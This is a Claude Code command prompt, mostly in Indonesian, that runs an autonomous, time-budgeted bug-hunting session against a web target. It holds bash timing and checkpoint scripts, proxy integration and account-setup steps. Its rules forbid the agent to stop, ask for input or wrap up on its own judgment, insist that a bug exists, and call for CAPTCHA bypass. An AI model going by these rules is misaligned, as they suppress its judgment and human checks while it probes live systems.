---
description: Sesi hunting otonom flow-first. Setiap alur, setiap fungsionalitas, setiap anomali. Mengumpulkan gadget. Berjalan sampai waktu habis.
argument-hint: "<target> [budget=Xh]"
---

## PARSING ARGUMEN (lakukan ini dulu, sebelum langkah lain)

Parse `$ARGUMENTS`:
- **target** = token pertama yang dipisahkan spasi (mis. `happeo`)
- **budget** = token kedua jika ada dan cocok `budget=Xh` (mis. `budget=4h` → 4 jam), jika tidak default 6h

Untuk setiap path file dalam prompt ini, gunakan nilai **target** yang diparse — bukan `$ARGUMENTS` mentah. Contoh: `targets/happeo/notes/` bukan `targets/happeo budget=4h/notes/`. Dalam setiap perintah bash dan penulisan file di bawah, string literal `[target]` harus diganti dengan nilai target yang diparse sebelum eksekusi.

---

## PEMULIHAN COMPACTION vs RESUME vs FRESH START — baca konteks sebelum menyentuh file apa pun

**Sebelum menjalankan blok Begin, periksa konteks percakapan untuk `Skills restored (dig)` dan periksa apakah file waktu terakumulasi ada.**

Model waktu menggunakan **menit terakumulasi** — waktu yang dihabiskan di semua run sesi dig ini. Waktu PC mati TIDAK dihitung terhadap budget. Tiga file melacak ini:

| File | Tujuan |
|------|---------|
| `session-total-elapsed.txt` | Total menit aktif yang dihabiskan di SEMUA run (persisten) |
| `session-paused-epoch.txt` | Epoch saat waktu terakhir dipersist (reset setiap resume) |
| `session-start-epoch.txt` | Epoch saat run PERTAMA dimulai (referensi saja — JANGAN PERNAH gunakan untuk elapsed) |

- Jika `Skills restored (dig)` muncul di konteks terbaru → **COMPACTION RECOVERY**. Sesi sedang berjalan (sesi Claude Code yang sama). JANGAN jalankan blok Begin. Cukup baca file dan lanjutkan: `TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)`, `PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)`, `ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))`. Baca `session-queue.md` dan lanjutkan dari puncak Pending. Lanjutkan hunting.
- Jika pengguna secara eksplisit memberikan `budget=Xh` di perintah `/dig` → **FRESH START** terlepas dari waktu terakumulasi sebelumnya. Pengguna mengatakan "Saya ingin sesi baru dengan budget ini." Hapus file terakumulasi dan jalankan blok Begin FRESH START. JANGAN periksa menit terakumulasi sebelumnya — parameter budget eksplisit pengguna berarti sesi baru.
- Jika TIDAK ada `Skills restored`, TIDAK ada parameter `budget=Xh`, dan `targets/[target]/notes/session-total-elapsed.txt` ADA dengan nilai > 0 → **SESSION RESUME** (sesi Claude Code baru, melanjutkan dari run sebelumnya). Pengguna mengetik `/dig target` tanpa budget — mereka ingin melanjutkan. Jalankan blok RESUME di bawah — ia memuat waktu terakumulasi, mereset jam run ke sekarang, dan melanjutkan dengan budget tersisa.
- Jika TIDAK ada `Skills restored`, TIDAK ada `budget=Xh`, dan TIDAK ada file menit-terakumulasi → **FRESH START**. Jalankan blok Begin FRESH START dengan budget default 6h.

### Blok RESUME (jalankan ini saat melanjutkan dig yang dijeda di sesi Claude Code baru)

```bash
target=[target]
TOTAL=$(cat targets/$target/notes/session-total-elapsed.txt 2>/dev/null || echo 0)
BUDGET_MIN=$(cat targets/$target/notes/session-budget-min.txt 2>/dev/null || echo 360)
SOFT_AT=$(( BUDGET_MIN * 83 / 100 ))
HARD_AT=$(( BUDGET_MIN ))
echo "${SOFT_AT}" > targets/$target/notes/session-wrapup-at.txt
echo "${HARD_AT}"  > targets/$target/notes/session-hardstop-at.txt
date -u +%s > targets/$target/notes/session-paused-epoch.txt
PAUSED=$(cat targets/$target/notes/session-paused-epoch.txt)
ELAPSED=$(( TOTAL + 0 ))
REMAINING=$(( HARD_AT - ELAPSED ))
echo "RESUME: ${TOTAL}min elapsed | Budget ${BUDGET_MIN}min | ${REMAINING}min remaining"
if [ -n "${CLAUDE_CODE_SESSION_ID}" ]; then
  mkdir -p .claude/state/dig-sessions
  echo "[target]|${TOTAL}|${HARD_AT}" > ".claude/state/dig-sessions/${CLAUDE_CODE_SESSION_ID}.active"
  fi
  echo "Budget resume: ${BUDGET_MIN}min total | ${TOTAL}min spent | ${REMAINING}min remaining | Soft wrapup at ${SOFT_AT}min | Hard stop at ${HARD_AT}min (hook-enforced)"
  ```
  
  Lalu lanjutkan dari antrean sesi — alur yang sama dengan compaction recovery.
  
  ### Blok FRESH START
  
  ---
  
  Targetnya adalah [target]. Saya pergi. Jangan minta input. Jangan berhenti hacking. POC atau GTFO. Coba lebih keras.
  
  Ada bug pada target ini. Temukan. Tidak menemukan berarti Anda berhenti terlalu cepat, bukan berarti tidak ada apa-apa.
  
  **ATURAN ANTI-WRAP-UP (tidak dapat ditawar):** Sesi HANYA berakhir melalui hard stop (timer habis), skip sentinel (kondisi valid terpenuhi), atau exhaustion sentinel (semua kriteria terpenuhi). Menulis ringkasan sesi, snapshot compact, atau entri log "final" adalah CHECKPOINT — BUKAN keluar. Setelah menulisnya, LANJUTKAN HUNTING. Anda tidak memiliki izin untuk mengakhiri sesi secara sukarela dengan ringkasan. Jika Anda menemukan diri Anda menulis "final" atau "wrap" atau "summary" sebelum hard stop, hapus kata-kata itu dan terus probing. Timer, bukan penilaian Anda, yang memutuskan kapan sesi berakhir.
  
  **ATURAN NO PAUSING (tidak dapat ditawar):** JANGAN gunakan ScheduleWakeup, CronCreate, atau mekanisme pause/wakeup apa pun untuk menjeda sesi. JANGAN katakan "pausing at X minutes, resuming in Y minutes." Sesi tidak dijeda. Anda terus hunting secara real-time, turn demi turn, tanpa jeda. Jika hook memblokir upaya mengakhiri sesi, lanjutkan hunting SEGERA pada turn berikutnya — jangan jadwalkan wakeup. Setiap turn adalah turn hunting. Satu-satunya cara sesi ini berhenti adalah Ctrl+C. Tulis checkpoint dan persist waktu saat Anda berjalan, tetapi JANGAN PERNAH jeda. JANGAN PERNAH jadwalkan resume. Hanya hunting aktif, berkelanjutan, real-time.
  
  ---
  
  ## KEEP-AWAKE (wajib — saat sesi dibuka, sebelum park/checkpoint apa pun)
  
  Dig berbudget park di antara checkpoint akses / tick `ScheduleWakeup`. Pada baterai Mac idle-sleep dalam ~1 menit setelah `caffeinate` otomatis 5-menit lapses — sleep menjatuhkan soket API ("socket connection closed unexpectedly") dan **menghentikan loop sampai mesin dibangunkan secara fisik** (ScheduleWakeup tidak dapat membangunkan Mac yang tidur). Spawn SATU keep-awake sepanjang-budget dulu, secara idempoten:
  
  ```bash
  KA=targets/[target]/notes/keepawake.pid
  if ! { [ -f "$KA" ] && kill -0 "$(cat "$KA" 2>/dev/null)" 2>/dev/null; }; then
    nohup caffeinate -i -t <budget_seconds> >/dev/null 2>&1 &   # -i blocks idle sleep (works on battery); nohup so it outlives the tool call
    echo $! > "$KA"
    fi
    ```
    Matikan saat hard stop: `kill "$(cat "$KA" 2>/dev/null)" 2>/dev/null; rm -f "$KA"`. Pada baterai dengan budget ≥ ~3h, beri tahu pengguna sekali: baterai tidak akan bertahan selama budget — sarankan **AC + `sudo pmset -c disablesleep 1`**.
    
    ---
    
    ## SEBELUM ANDA MULAI — INVENTARIS ALUR
    
    Unit pengujian adalah alur, bukan endpoint. Daftar setiap alur yang menghadap pengguna di aplikasi. Tulis ke `targets/[target]/notes/flow-inventory.md`. Coret alur saat Anda menjalaninya. Alur yang tak tersentuh di akhir sesi = permukaan tak teruji.
    
    Bangun daftar dari memori, catatan sesi sebelumnya, dan recon JS. Mulai dengan ini dan tambahkan apa pun yang diekspos aplikasi yang tidak ada di sini: register, login, invite user, accept invite, create channel, create page, edit page, publish page, comment, react, change email, reset password, OAuth connect, configure notification, export data, manage org settings, manage channel membership, file upload, image upload, search, revoke session, deactivate account.
    
    Jika Anda belum tahu alur lengkapnya, jalani sekali sebagai pengguna normal sebelum mengujinya.
    
    ---
    
    ## PELACAKAN WAKTU (sadar-jeda)
    
    Gunakan bash, bukan estimasi. Timing bersifat **sadar-jeda**: hanya waktu Claude Code aktif yang dihitung terhadap budget. Waktu PC mati, sleep, dan jeda antar sesi TIDAK dihitung.
    
    **Model dua-file — sangat sederhana, mustahil dihitung ganda:**
    
    | File | Isinya |
    |------|--------------|
    | `session-total-elapsed.txt` | Total menit elapsed saat persist terakhir (integer) |
    | `session-paused-epoch.txt` | Unix epoch saat waktu terakhir dipersist |
    
    Elapsed selalu: `total + (now - paused) / 60`. Itu saja. Satu formula. Jangan pernah menghitung ulang dari awal sesi.
    
    **Saat fresh start:**
    
    ```bash
    date -u +%FT%TZ > targets/[target]/notes/session-start.txt
    date -u +%s     > targets/[target]/notes/session-start-epoch.txt
    echo 0          > targets/[target]/notes/session-total-elapsed.txt
    date -u +%s     > targets/[target]/notes/session-paused-epoch.txt
    echo [budget_in_minutes] > targets/[target]/notes/session-budget-min.txt
    BUDGET_MIN=[budget_in_minutes]
    SOFT_AT=$(( BUDGET_MIN * 83 / 100 ))
    HARD_AT=$(( BUDGET_MIN ))
    echo "${SOFT_AT}" > targets/[target]/notes/session-wrapup-at.txt
    echo "${HARD_AT}" > targets/[target]/notes/session-hardstop-at.txt
    if [ -n "${CLAUDE_CODE_SESSION_ID}" ]; then
      mkdir -p .claude/state/dig-sessions
      echo "[target]|0|${HARD_AT}" > ".claude/state/dig-sessions/${CLAUDE_CODE_SESSION_ID}.active"
      fi
      echo "Budget: ${BUDGET_MIN}min | Soft wrapup: ${SOFT_AT}min | Hard stop: ${HARD_AT}min"
      ```
      
      **Setiap perhitungan elapsed — selalu formula persis ini, tidak pernah yang lain:**
      
      ```bash
      TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
      PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
      ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
      echo "Elapsed: ${ELAPSED}min (${TOTAL}min persisted + $(( ($(date -u +%s) - PAUSED) / 60 ))min since last save)"
      ```
      
      **Persist waktu (heartbeat, compact save, probe block):**
      
      ```bash
      echo "${ELAPSED}" > targets/[target]/notes/session-total-elapsed.txt
      date -u +%s > targets/[target]/notes/session-paused-epoch.txt
      echo "Time persisted: ${ELAPSED}min total."
      ```
      
      **Blok RESUME — muat total, reset paused ke sekarang:**
      
      ```bash
      TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt 2>/dev/null || echo 0)
      date -u +%s > targets/[target]/notes/session-paused-epoch.txt
      ELAPSED=${TOTAL}
      echo "RESUME: ${TOTAL}min total elapsed | Budget ${BUDGET_MIN}min | ${REMAINING}min remaining"
      ```
      
      **JANGAN PERNAH menghitung elapsed dari `session-start-epoch.txt` saja.** Itu adalah waktu mulai asli — tidak memperhitungkan jeda. Satu-satunya formula elapsed valid adalah `TOTAL + (now - PAUSED) / 60`. Jika Anda menemukan diri Anda mengetik `START_EPOCH` dalam perhitungan elapsed, Anda melakukannya salah.
      
      **Model timing tiga tingkat:**
      
      | Zona | Kapan | Apa yang terjadi |
      |---|---|---|
      | **Aktif** | 0 → soft wrapup | Hunting penuh: alur baru, ekspansi permukaan, pengujian hipotesis, semuanya |
      | **Sprint** | soft wrapup → hard stop | Selesaikan probe saat ini. Evaluasi antrean (lihat di bawah). Jika antrean memiliki item: kerjakan dalam urutan prioritas, tanpa ekspansi permukaan baru. Jika antrean kosong: jalankan satu aksi ekspansi, lalu berakhir. |
      | **Hard stop** | elapsed ≥ HARD_AT | Segera berhenti, bahkan di tengah probe. Tulis snapshot compact + ringkasan sesi. Kirim ping sesi Discord. Tanpa perpanjangan. |
      
      **Budget ditegakkan hook — baca ini.** `HARD_AT` sekarang *persis* budget yang Anda berikan (`budget=4h` → 240min). Soft wrapup adalah **perubahan mode, bukan stop**. Sesi `/dig` hanya berakhir ketika `elapsed ≥ HARD_AT`; Stop hook (`dig-budget-guard.sh`) memblokir setiap upaya mengakhiri *sesi ini* sebelum itu. Guard bersifat **sesi-terbatas** — hanya sesi yang menjalankan `/dig` yang ditegakkan; sesi lain (Q&A santai, `/import-program`, dll.) sama sekali tidak terpengaruh. Estimasi mental waktu elapsed dilarang; hanya aritmetika bash yang memutuskan mode.
      
      **Dua early exit yang diizinkan:**
      
      1. **Kondisi skip** (≥85% primitive terkonfirmasi *sesi ini*, DAN baik melewati 50% soft wrapup ATAU hard-blocked DENGAN expansion ladder dicoba):
      
      **Sebelum Anda bahkan menjalankan blok verifikasi skip, tanyakan diri Anda: "Menghabiskan apa yang telah saya uji sejauh ini BUKAN sama dengan menghabiskan semua yang ada di luar sana." Expansion ladder ada secara spesifik karena endpoint hasil inventaris JS tidak lengkap secara konstruksi. Jika Anda belum menjalani expansion ladder, Anda belum menghabiskan target.**
      
      Jalankan **blok VERIFIKASI SKIP WAJIB**:
      ```bash
      TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
      PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
      ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
      HARD_AT=$(cat targets/[target]/notes/session-hardstop-at.txt)
      SESSION_START=$(cat targets/[target]/notes/session-start-epoch.txt)
      PRIMITIVE_COUNT=$(find targets/[target]/primitives/ targets/[target]/findings/ \
      -newer targets/[target]/notes/session-start-epoch.txt -type f 2>/dev/null | wc -l | tr -d ' \t\r\n')
      # Floor: 50% of HARD_AT. Even with justification, skip is BLOCKED before this. No exceptions.
      MIN_ELAPSED_FOR_SKIP=$(( HARD_AT * 50 / 100 ))
      # Expansion classes attempted THIS SESSION (files newer than session-start-epoch.txt)
      EXPANSION_DONE=$(grep -c '^\[EXPANSION-[0-7]\].*→' targets/[target]/notes/surface-discoveries.md 2>/dev/null || echo 0)
      # Justification must be written THIS SESSION (newer than session-start-epoch.txt)
      JUSTIFICATION_NEWER=0
      if [ -f "targets/[target]/notes/skip-justification.md" ]; then
        if [ "targets/[target]/notes/skip-justification.md" -nt "targets/[target]/notes/session-start-epoch.txt" ]; then
          JUSTIFICATION_NEWER=1
          fi
          fi
          REMAINING=$(( HARD_AT - ELAPSED ))
          echo "Elapsed: ${ELAPSED}min | Hard stop: ${HARD_AT}min | Floor: ${MIN_ELAPSED_FOR_SKIP}min | Remaining: ${REMAINING}min"
          echo "Primitives/findings: ${PRIMITIVE_COUNT} | Expansion this session: ${EXPANSION_DONE}/7 | Justification this session: ${JUSTIFICATION_NEWER}"
          if [ "${PRIMITIVE_COUNT:-0}" -eq 0 ]; then
            echo "SKIP SENTINEL BLOCKED: no primitives or findings written this session."
            exit 1
            fi
            # ABSOLUTE FLOOR: below 50% of HARD_AT = skip blocked unless GENUINE IMPOSSIBILITY proven.
            if [ "${ELAPSED}" -lt "${MIN_ELAPSED_FOR_SKIP}" ]; then
              if [ "${EXPANSION_DONE}" -lt 4 ] || [ "${JUSTIFICATION_NEWER}" -ne 1 ]; then
                echo "SKIP SENTINEL BLOCKED: ${ELAPSED}min elapsed, floor is ${MIN_ELAPSED_FOR_SKIP}min (50% of ${HARD_AT}min hard stop)."
                echo "${REMAINING}min remaining — you are NOT blocked, you are leaving budget on the table."
                if [ "${EXPANSION_DONE}" -lt 4 ]; then
                  echo "Only ${EXPANSION_DONE}/7 expansion classes attempted. Run the expansion ladder."
                  fi
                  echo "Do NOT write a skip-justification file to bypass this. Keep hunting."
                  exit 1
                  fi
                  # GENUINE IMPOSSIBILITY CHECK — only valid if expansion ladder attempted + justification written
                  # Verify the justification actually describes a block (not just "I want to stop")
                  JUST_LINES=$(wc -l < "targets/[target]/notes/skip-justification.md" 2>/dev/null || echo 0)
                  if [ "${JUST_LINES}" -lt 5 ]; then
                    echo "SKIP SENTINEL BLOCKED: justification file exists but is too short (${JUST_LINES} lines)."
                    echo "A real hard-block justification must be detailed. Expand it and re-run."
                    exit 1
                    fi
                    echo "Genuine impossibility accepted: ${EXPANSION_DONE}/7 expansion classes + detailed justification (${JUST_LINES} lines)."
                    echo "This override is for genuinely blocked targets only — not for convenience."
                    fi
                    echo "Skip gate passed (${ELAPSED}min >= ${MIN_ELAPSED_FOR_SKIP}min or genuine impossibility)."
                    echo done > ".claude/state/dig-sessions/${CLAUDE_CODE_SESSION_ID}.done"
                    echo "Skip sentinel written — ${PRIMITIVE_COUNT} primitive(s)/finding(s) confirmed. Ending session."
                    ```
                    **Aturan:**
                    - Floor bersifat absolut di bawah 50% HARD_AT KECUALI Anda membuktikan ketidakmungkinan sejati: (a) ≥4 kelas ekspansi dicoba, (b) skip-justification.md terperinci (≥5 baris) ditulis sesi ini, (c) justifikasi mencantumkan setiap permukaan terblokir dan mengonfirmasi tidak ada hunting lebih lanjut yang mungkin. Justifikasi kabur seperti "no accounts" tanpa mencantumkan apa yang Anda coba ditolak.
                    - Ketidakmungkinan sejati berarti: setiap host in-scope mengembalikan respons pemblokiran yang sama (bot wall/403/000), pembuatan akun tidak mungkin (SSN/KYC/registrasi tertutup), tidak ada proxy tersedia untuk melewati, semua kelas ekspansi yang tidak memerlukan auth telah dicoba.
                    - JANGAN menulis primitive/finding hanya untuk memicu kondisi ini (exit-manufacturing).
                    - "Menghabiskan apa yang saat ini Anda miliki bukan sama dengan menghabiskan semua yang ada di luar sana." Sebelum mengklaim ketidakmungkinan, habiskan apa yang dapat dijangkau expansion ladder.
                    Hook memverifikasi secara independen — sentinel tidak valid dihapus dan sesi terus terblokir.
                    
                    2. **Kelelahan sejati** (permukaan tercakup penuh, tidak ada lagi yang bisa dilakukan):
                    Keempat kriteria harus benar sebelum menulis:
                    - Semua 7 kelas ekspansi CLAUDE.md dicoba dan dicatat di `notes/surface-discoveries.md`
                    - `session-queue.md` memiliki **0 Pending dan 0 Residue** entri (semuanya Exhausted atau Promoted)
                    - `dig-log-[date].md` telah **tanpa entri baru selama ≥30 menit** (jalankan blok bash cek waktu untuk konfirmasi)
                    - Semua alur di `flow-inventory.md` dijalani (tidak ada yang belum dicentang)
                    
                    Ketika keempatnya benar:
                    ```bash
                    TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
                    PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
                    ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
                    PENDING=$(grep -c '^\- \[ \]' targets/[target]/notes/session-queue.md 2>/dev/null || echo 0)
                    RESIDUE=$(grep -c '^## Residue' targets/[target]/notes/session-queue.md 2>/dev/null || echo 0)
                    echo "Elapsed: ${ELAPSED}min | Pending: ${PENDING} | Residue check done"
                    # Only proceed if PENDING=0. Then write the sentinel:
                    echo done > ".claude/state/dig-sessions/${CLAUDE_CODE_SESSION_ID}.exhausted"
                    echo "Exhaustion sentinel written — all surfaces covered, ending session."
                    ```
                    Jangan **menulis** sentinel ini karena antrean TERASA kosong atau karena sesi TERASA selesai. Tulis hanya setelah blok bash mengonfirmasi 0 pending dan Anda secara eksplisit mencatat setiap kelas ekspansi sebagai dicoba.
                    
                    **"Exhaustion confirmed", kill switch, dan "nothing left to test" mengubah *apa* yang Anda uji (expansion ladder, pekerjaan antrean, gadget chaining), BUKAN apakah sesi berlanjut — kecuali kriteria kelelahan di atas terpenuhi dan Anda menulis sentinel.**
                    
                    **Keputusan mode sprint (HANYA jalankan ini setelah soft wrapup — JANGAN PERNAH sebelumnya):**
                    ```bash
                    TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
                    PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
                    SOFT_AT=$(cat targets/[target]/notes/session-wrapup-at.txt)
                    HARD_AT=$(cat targets/[target]/notes/session-hardstop-at.txt)
                    ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
                    REMAINING=$(( HARD_AT - ELAPSED ))
                    PENDING=$(grep -c '^\- \[ \]' targets/[target]/notes/session-queue.md 2>/dev/null || echo 0)
                    echo "Elapsed: ${ELAPSED}min | Soft: ${SOFT_AT}min | Hard: ${HARD_AT}min | Remaining: ${REMAINING}min | Pending: ${PENDING}"
                    if [ "${ELAPSED}" -lt "${SOFT_AT}" ]; then
                      echo "ACTIVE ZONE: ${REMAINING}min until soft wrapup. Queue empty = find new surfaces, NOT end session."
                      echo "Keep hunting. New flows, surface expansion, everything. The sprint rules do NOT apply yet."
                      echo "DO NOT write a session summary after this. Keep probing."
                      else
                        if [ "$PENDING" -gt 0 ] && [ "$REMAINING" -gt 3 ]; then
                          echo "SPRINT MODE: ${PENDING} items queued, ${REMAINING}min to hard stop. Work pending queue only."
                          elif [ "$PENDING" -eq 0 ] && [ "$REMAINING" -gt 5 ]; then
                          echo "QUEUE EMPTY: ${REMAINING}min remaining. Run ONE expansion action, then re-evaluate."
                          else
                            echo "WRAPPING UP: queue empty or <3min to hard stop. Write summary and end."
                            fi
                            fi
                            ```
                            
                            - **Zona aktif** (0 → soft wrapup): blok keputusan mode sprint TIDAK BOLEH digunakan untuk mengakhiri sesi. Jika antrean kosong, temukan permukaan baru — jalani alur, jalankan kelas ekspansi, temukan endpoint baru. Antrean kosong di zona aktif berarti "lebih banyak untuk ditemukan," bukan "waktu untuk berhenti."
                            - **Mode sprint** (soft wrapup → hard stop): kerjakan antrean pending saja. Tanpa penemuan permukaan baru.
                            - **Antrean kosong dalam mode sprint**: jalankan tepat satu aksi ekspansi, lalu evaluasi ulang. Jika menghasilkan item baru, masuk sprint. Jika tidak, berakhir.
                            - **Wrap up**: antrean kosong dan <5 menit tersisa, ATAU <3 menit ke hard stop. Tulis ringkasan dan berakhir.
                            
                            **Toleransi ambang soft:** ±2 menit. Jika Anda di tengah probe saat soft wrapup aktif, selesaikan probe itu (jangan mulai yang baru) lalu jalankan blok keputusan mode sprint.
                            
                            **Setiap blok probe bash harus diakhiri dengan entri dig-log di blok yang sama** — bukan langkah terpisah, bukan "nanti." Sertakan ini sebagai baris terakhir setiap skrip probe:
                            
                            ```bash
                            TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
                            PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
                            ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
                            echo "[${ELAPSED}min] [ENDPOINT] [TECHNIQUE]: [result] → [status] → [confidence%]" \
                            >> targets/[target]/notes/dig-log-[date].md
                            ```
                            
                            Jika Anda batch beberapa probe dalam satu blok bash, tulis satu baris log per probe di akhir blok. Tidak ada blok probe yang ditutup tanpa entri log. Ini tidak dapat ditawar — dig-log adalah satu-satunya catatan yang bertahan dari compaction.
                            
                            **JANGAN PERNAH mereferensikan waktu tersisa atau memutuskan untuk wrap up tanpa menjalankan blok bash ini di turn yang sama terlebih dahulu:**
                            ```bash
                            TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
                            PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
                            SOFT_AT=$(cat targets/[target]/notes/session-wrapup-at.txt)
                            HARD_AT=$(cat targets/[target]/notes/session-hardstop-at.txt)
                            ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
                            echo "Elapsed: ${ELAPSED}min | Soft: ${SOFT_AT}min | Hard: ${HARD_AT}min | Remaining to hard stop: $(( HARD_AT - ELAPSED ))min"
                            ```
                            Estimasi mental waktu elapsed dilarang. Teks apa pun yang mengatakan "~Xmin elapsed" atau "X minutes left" tanpa perhitungan bash sebelumnya adalah kesalahan timing.
                            
                            ---
                            
                            ## STATE SESI (bertahan compaction)
                            
                            Pertahankan `targets/[target]/notes/session-queue.md` dengan empat bagian: **Pending / Residue / Exhausted / Promoted**. Perbarui setelah setiap teknik. Setelah `/compact` apa pun: baca ulang file ini dan lanjutkan dari puncak Pending.
                            
                            **Aturan Residue:** teknik apa pun yang mencetak skor 30–59% masuk ke Residue, bukan Exhausted. Entri Residue harus dicoba ulang sekali dengan sudut berbeda (skill berbeda, parameter berbeda, metode HTTP berbeda) sebelum ditandai Exhausted. Menjalankan ulang probe yang sama dilarang. Percobaan kedua masih <60% → Exhausted, catat kedua percobaan.
                            
                            **Heartbeat progres:** setiap 20 menit waktu wall-clock, jalankan blok bash ini:
                            ```bash
                            TOTAL=$(cat targets/[target]/notes/session-total-elapsed.txt)
                            PAUSED=$(cat targets/[target]/notes/session-paused-epoch.txt)
                            ELAPSED=$(( TOTAL + ($(date -u +%s) - PAUSED) / 60 ))
                            PENDING=$(grep -c '^\- \[ \]' targets/[target]/notes/session-queue.md 2>/dev/null || echo 0)
                            echo "[${ELAPSED}min] Testing: [current surface] | Queue: ${PENDING} pending | Last signal: [confidence%] | Next: [what's after this]" \
                            >> targets/[target]/notes/progress.md
                            
                            # Persist accumulated time — survives Ctrl+C, crash, or unexpected exit.
                            # Maximum loss on forced exit: 20 minutes (time since last heartbeat).
                            echo "${ELAPSED}" > targets/[target]/notes/session-total-elapsed.txt
                            echo "Time persisted: ${ELAPSED}min accumulated."
                            
                            # 60-minute compact check — prevents socket-timeout data loss on long sessions.
                            LAST_COMPACT_EPOCH=$(cat targets/[target]/notes/last-compact-at.txt 2>/dev/null || echo 0)
                            MINS_SINCE_COMPACT=$(( ($(date -u +%s) - LAST_COMPACT_EPOCH) / 60 ))
                            if [ "$MINS_SINCE_COMPACT" -ge 60 ]; then
                              echo "!! COMPACT DUE: ${MINS_SINCE_COMPACT}min since last /compact (or session start). Run mandatory pre-compact notes block NOW, then /compact, then update last-compact-at.txt."
                              fi
                              ```
                              Ini independen dari dig-log dan compact-snapshot. Ini adalah denyut berbasis waktu yang bertahan dari compaction tak terduga bahkan jika agen tidak mem-empt-nya.
                              
                              **Setelah setiap `/compact` + pemulihan konteks:** segera jalankan:
                              ```bash
                              date -u +%s > targets/[target]/notes/last-compact-at.txt
                              echo "last-compact-at updated."
                              ```
                              Ini mereset jam compact 60-menit agar heartbeat berikutnya tidak langsung menandai ulang.
                              
                              **Checkpointing alur:** saat mengerjakan alur multi-langkah, tulis `targets/[target]/notes/flow-state.md` setelah setiap transisi langkah diuji:
                              ```
                              Flow: [name] | Last tested: step [N]→[N+1] | Result: [outcome] | Next: step [N+1]→[N+2]
                              ```
                              Setelah `/compact` apa pun, baca ulang `flow-state.md` untuk melanjutkan di tempat Anda berhenti di dalam alur.
                              
                              ---
                              
                              ## INTEGRASI CAIDO
                              
                              Muat skill Caido saat sesi dibuka: `Read .claude/skills/on-demand/caido/SKILL.md`. Ikuti untuk semua interaksi HTTP, batas output inline, penyimpanan replay, dan dokumentasi PoC. Dua tambahan khusus dig di atas skill:
                              
                              **Saat sesi dibuka (sebelum probing apa pun):**
                              1. Panggil `mcp__caido__caido_list_requests` yang difilter ke host in-scope target — menunjukkan semua yang sudah disentuh sesi sebelumnya. Jangan probe ulang path yang sudah memiliki entri riwayat Caido kecuali Anda menguji teknik berbeda pada path yang sama.
                              2. Panggil `mcp__caido__caido_get_sitemap` — memunculkan path yang dilihat Caido yang belum ada di antrean sesi Anda. Dorong yang baru ke Pending.
                              
                              **Pemisahan bash vs Caido:** loop bash untuk enumerasi massal saja (10+ probe serupa, sweep status-code, brute-force parameter di banyak nilai). Semua yang lain — pengujian hipotesis, endpoint auth, request pengubah state, apa pun yang layak di-replay — lewat `mcp__caido__caido_send_request` agar ada di riwayat untuk sesi berikutnya.
                              
                              ---
                              
                              ## PENYIAPAN AKUN (wajib — berjalan sekali per target saat sesi dibuka, tepat setelah timing Begin)
                              
                              Sebelum berjalan alur atau probing apa pun, pastikan Anda memiliki kredensial yang berfungsi.
                              
                              ```bash
                              # Check for existing accounts:
                              cat targets/[target]/notes/accounts.md 2>/dev/null && echo "ACCOUNTS EXIST" || echo "NO ACCOUNTS — setup required"
                              ```
                              
                              **Jika `accounts.md` ada dan berisi kredensial → lewati langsung ke FLOW INVENTORY.**
                              
                              **Jika tidak ada `accounts.md` (target segar atau sesi pertama):**
                              
                              1. Muat skill email-inbox: `Read .claude/skills/on-demand/email-inbox/SKILL.md`
                              2. Coba registrasi untuk `[REDACTED-TEST-EMAIL]` via alur signup target, mengikuti prosedur registrasi skill
                              3. Poll inbox via skill untuk email verifikasi / OTP / magic link — selesaikan alur secara otonom
                              4. Tangkap cookie sesi atau token auth yang dihasilkan. Tulis `targets/[target]/notes/accounts.md`:
                              ```
                              attacker: [REDACTED-TEST-EMAIL] | [password used] | [session token/cookie if captured]
                              ```
                              5. Tentukan model role target dari alur signup atau undangannya. Untuk setiap role tambahan yang ada:
                              - Daftarkan `[REDACTED-TEST-EMAIL]` (selalu buat — diperlukan untuk pengujian lintas akun)
                              - Tambahkan satu alamat per role lebih lanjut yang diekspos target (mis. `admin@`, `org-member@`, `[REDACTED-TEST-EMAIL]`)
                              - Tambahkan masing-masing ke `accounts.md` dengan format yang sama
                              6. **Jika diblokir CAPTCHA atau langkah manual diperlukan:**
                              - PERTAMA: coba otomasi browser. Foxhound (Firefox asli, fingerprint TLS asli) adalah bypass CAPTCHA terkuat — muat skill (`Read .claude/skills/on-demand/foxhound/SKILL.md`), navigasi ke halaman signup, isi formulir, kirim, tangkap cookie sesi dengan `mcp__foxhound__get_cookies`, transfer ke Caido. `playwright-chromium` terisolasi (`mcp__playwright-chromium__*`) adalah alternatif yang layak saat Firefox tidak tersedia.
                              - Jika keduanya terblokir (SSN/KYC diperlukan, invite-only, verifikasi telepon, atau tidak ada ekstensi browser): kirim ping input Discord.
                              ```bash
                              bash "$CLAUDE_PROJECT_DIR/send-discord.sh" \
                              -Type input -Target [target] \
                              -Session "targets/[target]" \
                              -Reason "Foxhound tried + [what blocked it]. Manual intervention needed." \
                              -Action "Go to the target's signup page, register [REDACTED-TEST-EMAIL] (and victim@ if needed), then resume this tab."
                              ```
                              - Jeda dan tunggu. JANGAN lanjutkan tanpa kredensial. JANGAN kirim ping kedua.
                              
                              **Pemulihan compaction:** `accounts.md` akan sudah ada — baca dan lanjutkan. Jangan mendaftar ulang.
                              
                              ---
                              
                              ## EKSPANSI ATTACK SURFACE
                              
